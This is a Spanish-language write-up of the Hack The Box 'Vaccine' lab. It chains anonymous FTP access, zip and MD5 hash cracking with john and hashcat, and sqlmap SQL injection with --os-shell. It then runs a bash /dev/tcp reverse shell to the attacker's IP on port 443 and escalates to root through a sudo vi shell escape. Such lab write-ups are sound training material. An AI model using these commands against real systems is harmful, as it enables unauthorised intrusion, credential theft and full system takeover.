
# Vaccine writeup

**HTB starting point | tier 2 | very easy | linux |**

## Contexto

Vaccine es una maquina que nos introduce a una nueva fase del pentesting, nos habla de la importancia de "think outside the box" para poder resolver problemas que nos encontremos en el camino, ademas de que en el camino del pentesting nos vamos a encontrar con distintas vulnerabilidades desde algunas simples hasta algunas peligrosas. Partiendo de esto, el proposito de vaccine es enseñarnos la importancia del paso de la `enumeracion` y como es clave para develar cualquier sistema, incluso si este de primera mano se ve seguro.

*(Nota: el lab se hizo en dos sesiones — 9 y 10 de diciembre — y la maquina se respawneo entre ellas, por eso la IP cambia de 10.129.169.104 a 10.129.171.86.)*

## Enumeracion

Iniciamos como siempre con un reconocimiento activo sobre el objetivo usando `nmap` ejecutando:

```bash
sudo nmap -sC -sV 10.129.169.104 # ip del objetivo para esta ocasion
```

Teniendo el siguiente resultado:

![01-nmap.png](assets/01-nmap.png)

> [!Hallazgo] Podemos observar de primera mano que tenemos 3 puertos abiertos siendo estos el 21, en el cual hay un servicio ftp escuchando que permite ftp anonimo segun lo que observamos, tambien esta el puerto 22 con un servicio de SSH con openssh escuchando, y finalmente tenemos un servicio http escuchando en el puerto 80, siendo este al parecer un servidor web apache.

Bien, dado que no tenemos credenciales conocidas para loguearnos en el objetivo por medio de SSH, y habiendo identificado un servicio FTP que permite login anonimo, vamos a intentar loguearnos por ahi, por lo que ejecutamos el siguiente comando:

```bash
ftp 10.129.169.104
```

Teniendo el siguiente resultado:

![02-ftp-anonymous.png](assets/02-ftp-anonymous.png)

> [!Hallazgo] Logramos acceder al sistema por medio de ftp con el usuario `Anonymous`. Siendo que permite ftp anonimo, la contraseña no tiene mucha importancia: en la mayoria de los casos podemos dar enter y dejar en blanco esa seccion o poner cualquier cosa. A parte de esto, ya dentro del sistema listamos con `ls` los elementos del directorio actual, donde vemos un archivo interesante de nombre `backup.zip`.

Luego procedemos con la exfiltracion de la informacion encontrada, siendo esta el `backup.zip`, hacia nuestra maquina. Esto lo hacemos haciendo uso del siguiente comando:

```bash
get backup.zip
```

Teniendo el siguiente resultado:

![03-get-backup-zip.png](assets/03-get-backup-zip.png)

Bien, vemos que la exfiltracion fue exitosa y que el .zip se descargo correctamente en nuestra maquina, por lo cual a continuacion intentamos extraer el zip en nuestra maquina.

![04-zip-password-protected.png](assets/04-zip-password-protected.png)

Vemos que el .zip esta protegido por contraseña, por lo que no nos es posible acceder a el incluso habiendo probado suerte con contraseñas comunes.

Bien, dado que el archivo tiene contraseña tenemos que hacer uso de una herramienta llamada **John the Ripper**, cuya principal funcion es crackear contraseñas para casos como este.

John the Ripper viene preinstalado por defecto en los SO para ciberseguridad como lo son parrot o kali, pero en caso de no tenerlo simplemente lo instalamos con:

```bash
sudo apt install john
```

Bien, John the Ripper crackea las contraseñas utilizando el hash de estas mismas, por lo que con el formato en el que tenemos actualmente el .zip no podremos simplemente hacer algo como `john backup.zip` porque simplemente no va a funcionar. Primero convertiremos el zip en hash utilizando `zip2john`, el cual es un modulo de la herramienta antes mencionada. Ejecutamos el siguiente comando:

```bash
zip2john backup.zip > hashes
```

![05-zip2john.png](assets/05-zip2john.png)

Bien, vemos que zip2john convirtio exitosamente estos hashes, por lo que si queremos corroborarlo lo hacemos con un simple `cat`:

![06-cat-hashes.png](assets/06-cat-hashes.png)

Vemos que efectivamente el proceso no tuvo ningun inconveniente, por lo que pasamos al siguiente paso: crackear las contraseñas a partir de estos hashes. John no adivina las contraseñas por arte de magia: lo hace de distintas formas, y una de ellas es usar un wordlist para probar y comparar candidatos hasta encontrar la contraseña original. Usamos el siguiente comando:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes
```

![07-john-crack.png](assets/07-john-crack.png)

Vemos que john crackeo exitosamente la contraseña y, habiendo hecho esto, nuevamente pasamos a tratar de descomprimir el archivo .zip, teniendo el siguiente resultado:

![08-unzip-ok.png](assets/08-unzip-ok.png)

Bien, ahora procedemos a leer los archivos que habia dentro del zip, empezando por el `index.php`:

![09-index-php-creds.png](assets/09-index-php-creds.png)

> [!Hallazgo] Observamos que dentro del archivo `index.php` hay credenciales hardcodeadas: el usuario y la contraseña, lo cual es un gran riesgo. Pero viendo la secuencia que tiene la contraseña, parece ser que esta hasheada, por lo que tenemos que crackearla.

Para crackear esta nueva contraseña, de primera mano tenemos que identificar el tipo de hash que tiene, por lo que usaremos la herramienta `hashid` para identificar el tipo de hash usando el siguiente comando:

```bash
hashid [hash] # En este caso 2cb42f8734ea607eefed3b70af13bbd3
```

Teniendo el siguiente resultado:

![10-hashid.png](assets/10-hashid.png)

> [!Hallazgo] En este caso hashid nos arrojo varios resultados candidatos. Vamos a optar por **md5**: no por ser el mas moderno (al contrario, es un algoritmo viejo), sino porque es el mas comun y probable en entornos web/PHP, que es nuestro contexto. Los demas candidatos que lista hashid son algoritmos menos probables para este escenario; si md5 no hubiera funcionado, el siguiente paso era probar con los otros.

Bien, para ello primero tenemos que guardar el hash para que alguna de las herramientas de crackeo que usamos pueda leerlo. En este caso yo lo hare ejecutando el siguiente comando:

```bash
echo '2cb42f8734ea607eefed3b70af13bbd3' > hash1
```

En este caso el comando crea un archivo de texto plano llamado `hash1`, el cual es un formato aceptado por `hashcat` o `john the ripper`, y agrega el hash a este mismo.

![11-echo-hash1.png](assets/11-echo-hash1.png)

Observamos que hash1 se creo exitosamente, por lo que procedemos a crackear la contraseña. En este caso usaremos `hashcat` haciendo uso del siguiente comando:

```bash
hashcat -a 0 -m 0 hash1 /usr/share/wordlists/rockyou.txt
```

Que hace este comando? La wordlist se la pasamos nosotros explicitamente al final (`rockyou.txt`, la misma que usamos con john). Las banderas en este caso: `-a` indica a hashcat el modo de ataque, con un parametro de 0 que indica ataque por diccionario (wordlist), y `-m` para indicar el tipo de hash que estamos atacando, con el 0 para indicar que es md5.

![12-hashcat-crack.png](assets/12-hashcat-crack.png)

Vemos que hashcat crackeo exitosamente la contraseña, por lo que ya podemos avanzar a la siguiente fase.

Anteriormente vimos que habia un servidor http escuchando en el puerto 80, lo cual nos lleva al navegador.

![13-web-login.png](assets/13-web-login.png)

Donde vemos que tenemos un login para megacorp.

![14-dashboard-logged-in.png](assets/14-dashboard-logged-in.png)

Habiendo ingresado las credenciales que previamente adquirimos, logramos loguearnos exitosamente en la pagina del objetivo.

Viendo la pagina inicial, a primera vista no vemos gran cosa o informacion muy valiosa, pero viendo que dice `MegaCorp Car Catalogue` podemos deducir que es un catalogo, por lo tanto es posible que este conectado a una base de datos.

## Acceso inicial

Viendo que el catalogo tiene conexion a una base de datos, podemos probar si esta es vulnerable a inyeccion SQL. Podriamos hacerlo de forma manual, pero en este caso usaremos una herramienta automatizada llamada `sqlmap`.

Nuevamente, siendo una herramienta importante, por lo general viene preinstalada en los SO dedicados a la ciberseguridad, bien sea parrot o kali, pero en caso de no estar instalada se puede instalar de la siguiente forma:

```bash
sudo apt install sqlmap
```

Bien, ahora, para que sqlmap pueda encontrar alguna vulnerabilidad en nuestro objetivo, necesitamos la `cookie` para autenticarse. Para esto podriamos usar herramientas como burpsuite para interceptar peticiones web, pero en este caso la guia nos insta a usar una extension, siendo en mi caso la de firefox:

https://addons.mozilla.org/en-US/firefox/addon/cookie-editor/

![15-cookie-editor-fail.png](assets/15-cookie-editor-fail.png)

> [!Hallazgo] Observamos que la extension tiene algun problema, dado que no podemos acceder a la URL, por lo que debemos buscar otra alternativa.

En la guia se menciona a burpsuite, por lo que podemos optar por esta herramienta y, si bien es una herramienta que aun no se usar muy bien o no domino, podemos intentarlo.

![16-burp-new-target.png](assets/16-burp-new-target.png)

Al abrir burpsuite simplemente iniciamos un nuevo proyecto y nos vamos a la seccion de target, donde ponemos nuevo target, lo cual nos abre una nueva pestaña en el navegador donde ponemos nuevamente la URL, siendo en este caso la IP. Bien, dado que nuestro objetivo no es mapear el sitio por completo sino simplemente extraer la cookie de sesion, primero vamos a ver las peticiones que ya mapeamos al simplemente ingresar al sitio:

![17-burp-requests.png](assets/17-burp-requests.png)

Vemos que de momento mapeamos 8 peticiones, pero las que nos interesan se encuentran en las que tienen un metodo `POST`, porque es el que usamos para autenticarnos en la pagina, teniendo el siguiente resultado:

![18-burp-post-cookie.png](assets/18-burp-post-cookie.png)

> [!Hallazgo] Vemos que efectivamente aqui obtenemos la cookie que estabamos buscando.

Ahora si podemos usar sqlmap para buscar si es vulnerable o no con el siguiente comando:

```bash
sqlmap -u 'http://10.129.171.86/dashboard.php?search=any+query' --cookie="PHPSESSID=toog83p412gtoumulm2p03kc40"
# En este caso siendo nuestra cookie toog83p412gtoumulm2p03kc40
```

Teniendo el siguiente resultado:

![19-sqlmap-detection.png](assets/19-sqlmap-detection.png)

Bien, se cumplio nuestro objetivo, que era averiguar si el objetivo era vulnerable o no a inyeccion sql. Y siendo que si lo es, nuevamente usaremos sqlmap, pero en este caso para inyectar codigo. La guia nos insta a usar el siguiente flag, `--os-shell`, el cual en resumidas cuentas inyecta codigo para poder ejecutar comandos en la maquina y luego escalar privilegios, usando el siguiente comando:

```bash
sqlmap -u 'http://10.129.171.86/dashboard.php?search=any+query' --cookie="PHPSESSID=toog83p412gtoumulm2p03kc40" --os-shell
```

Teniendo el siguiente resultado:

![20-sqlmap-os-shell.png](assets/20-sqlmap-os-shell.png)

> [!Hallazgo] Logramos acceder al objetivo y ejecutar comandos exitosamente.

![21-os-shell-ls.png](assets/21-os-shell-ls.png)

Vemos que al intentar un comando tan simple como lo es `ls` la interaccion nos es incomoda, por lo que ejecutaremos el siguiente payload en el objetivo para mayor comodidad:

```bash
bash -c "bash -i >& /dev/tcp/10.10.14.61/443 0>&1" # En este caso 10.10.14.61 es nuestra IP
```

Que es este payload? Es un payload de reverse shell que se conecta por medio del puerto 443, pero para que funcione primero debemos poner a nuestra maquina a escuchar por ese puerto, haciendo uso del siguiente comando:

```bash
sudo nc -lvnp 443
```

![22-nc-listener.png](assets/22-nc-listener.png)

Bien, vemos que nuestra maquina esta escuchando correctamente por ese puerto, por lo que procedemos a ejecutar el payload en el objetivo.

![23-payload-exec.png](assets/23-payload-exec.png)

Ahora volvemos al terminal de escucha:

![24-reverse-shell-caught.png](assets/24-reverse-shell-caught.png)

Bien, vemos que logramos el acceso y procedemos a hacer que el terminal sea interactivo con la siguiente secuencia de comandos:

```bash
# 1. Dentro de la shell de la victima: spawnear bash con pty
python3 -c 'import pty;pty.spawn("/bin/bash")'
# 2. Presiona Ctrl+Z (tecla, no comando) — suspende la sesion y vuelves al prompt de Kali
# 3. En TU terminal Kali: modo crudo sin eco local
stty raw -echo
# 4. Vuelves a traer la shell al frente
fg
# 5. Dentro de la shell de la victima otra vez: definir el tipo de terminal
export TERM=xterm
# 6. (Opcional) resetear la terminal para limpiar artifacts
reset
```

Bien, tras este proceso nos dirigimos a `/var/lib/postgresql/`, dado que se nos indica que ahi esta el flag:

![25-user-flag.png](assets/25-user-flag.png)

Vemos que efectivamente ahi se encuentra el flag y, habiendo capturado la bandera, seguimos con la siguiente fase.

## Escalacion de privilegios

Actualmente somos el usuario `postgres` y no conocemos la contraseña para el, pero podemos chequear nuestros privilegios con sudo:

![26-sudo-l-oshell.png](assets/26-sudo-l-oshell.png)

Vemos que por defecto no podemos acceder al superusuario, por lo que vamos a intentar buscar la contraseña en `/var/www/html`, esto dado que la maquina usa php y sql, por lo que a lo mejor encontramos de nuevo credenciales hardcodeadas.

![27-var-www-html.png](assets/27-var-www-html.png)

Vemos que efectivamente aqui se encuentran este tipo de archivos, por lo que procedemos a leer `dashboard.php`, dado que en `index.php` ya habiamos buscado y encontrado credenciales que ya nos sirvieron a nuestro proposito previamente, teniendo el siguiente resultado:

![28-dashboard-php-creds.png](assets/28-dashboard-php-creds.png)

> [!Hallazgo] En esta linea donde se ejecuta un try observamos que nuevamente estan hardcodeadas las credenciales, en este caso para el usuario de `postgres`.

Bien, dado que este payload de reverse shell depende de un proceso padre que puede caerse por timeout, para no tener que estar ingresando y ejecutando esto una y otra vez, y dado que previamente identificamos un servicio SSH a la escucha y conseguimos la credencial, nos vamos a loguear desde ahi de la siguiente forma:

```bash
ssh postgres@10.129.171.86
```

![29-ssh-postgres.png](assets/29-ssh-postgres.png)

Bien, vemos que el logueo por ssh fue exitoso y nuevamente ejecutamos `sudo -l` para ver que privilegios tenemos:

![30-sudo-l-ssh.png](assets/30-sudo-l-ssh.png)

Bien, tenemos permisos de sudo para editar el archivo `pg_hba.conf` usando `vi`, ejecutando `sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf`. Consultaremos GTFOBins para ver como abusar de este privilegio:

[https://gtfobins.github.io/gtfobins/vi/#sudo](https://gtfobins.github.io/gtfobins/vi/#sudo)

![31-gtfobins-vi.png](assets/31-gtfobins-vi.png)

Bien, aca vemos en la pagina las opciones de comando, por lo que ejecutaremos en el objetivo:

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf -c ':!/bin/sh' /dev/null
```

![32-vi-args-rejected.png](assets/32-vi-args-rejected.png)

Vemos que falla. GTFOBins muestra varias formas de abusar de `vi` con sudo, pero la mayoria requieren argumentos extra como `-c` o archivos adicionales, que nuestra regla de sudoers no permite: solo coinciden los comandos exactos como:

```
/bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Intentarlo con argumentos extra es rechazado por sudo. Pero no los necesitamos: `vi` puede ejecutar comandos del sistema desde su modo de comandos con `:!comando`, y como `vi` corre como root, ese comando hereda los privilegios. Entonces:

```
:set shell=/bin/sh
:shell
```

Primero ejecutamos el comando exacto que sudoers si permite:

```bash
sudo /bin/vi /etc/postgresql/11/main/pg_hba.conf
```

Y dentro del editor ejecutamos esa secuencia de arriba (`:set shell=/bin/sh` y luego `:shell`).

> [Nota] En editores como `vi`, para poder poner un comando siempre debemos poner primero `:`.

> [Nota] No tome pantallazos dentro del editor vi.

Pero si ejecutamos los pasos de arriba correctamente deberiamos ver lo siguiente:

![33-root-whoami.png](assets/33-root-whoami.png)

Y efectivamente, al ejecutar `whoami` vemos que actualmente somos `root`. Finalmente buscamos el ultimo flag dentro de la carpeta `/root`, teniendo el siguiente resultado:

![34-root-flag.png](assets/34-root-flag.png)

Bien, capturamos exitosamente el ultimo flag utilizando `cat`, lo que nos lleva a terminar el laboratorio.

## Lecciones
- **El recon guarda las respuestas:** el `backup.zip` del FTP anonimo tenia las credenciales del login web. Todo artefacto descargable se baja, aunque todavia no sepamos para que sirve.
- **Flujo de crackeo de un zip protegido:** `zip2john` (zip → hash) → `john --wordlist=rockyou.txt` → descomprimir. John no toma el zip directo.
- **Crackear ≠ descifrar:** un hash no se revierte; se prueban candidatos del diccionario hasta encontrar el original. `hashid` da candidatos, no certezas — se elige el mas probable para el contexto (web/PHP → md5) y si falla se prueban los demas.
- **hashcat:** `-a 0` = ataque por diccionario, `-m 0` = md5, y la wordlist se pasa explicitamente (no hay default).
- **sqlmap detras de login necesita `--cookie`:** la cookie de sesion se extrae con BurpSuite (request POST del login). Sin cookie, sqlmap golpea el login, no el dashboard.
- **os-shell incomodo → reverse shell + pty:** payload bash por el 443 a un `nc -lvnp 443`, y la secuencia `python3 pty` → Ctrl+Z → `stty raw -echo` → `fg` → `export TERM=xterm` para una terminal interactiva de verdad.
- **Persistencia propia:** en vez de depender de la reverse shell (que muere con el proceso padre), conseguir credenciales y entrar por SSH da una sesion estable.
- **sudoers con comando exacto:** si la regla es `/bin/vi /etc/postgresql/11/main/pg_hba.conf`, sudo rechaza argumentos extra (el `-c ':!/bin/sh'` de GTFOBins falla). El workaround: ejecutar el comando exacto permitido y, DENTRO de vi, `:set shell=/bin/sh` + `:shell`. GTFOBins da la tecnica; sudoers define que variante podes usar.

## Preguntas de la máquina
(pendiente: pegar las preguntas de HTB con sus respuestas)

## Conexión con...
- Appointment: alla hicimos SQLi manual (`admin'#`); aca sqlmap automatiza y llega a ejecucion de comandos — mismo concepto, otra potencia.
- Tier 0/1 (Fawn, Dancing, Redeemer, Sequel): un servicio mal configurado = flag. Vaccine es el salto a Tier 2: el servicio mal configurado es solo la puerta de entrada a una cadena (FTP → zip → hash → login → SQLi → RCE → privesc).
- Primera vez con BurpSuite y con GTFOBins: dos herramientas que quedan para todo lo que viene.
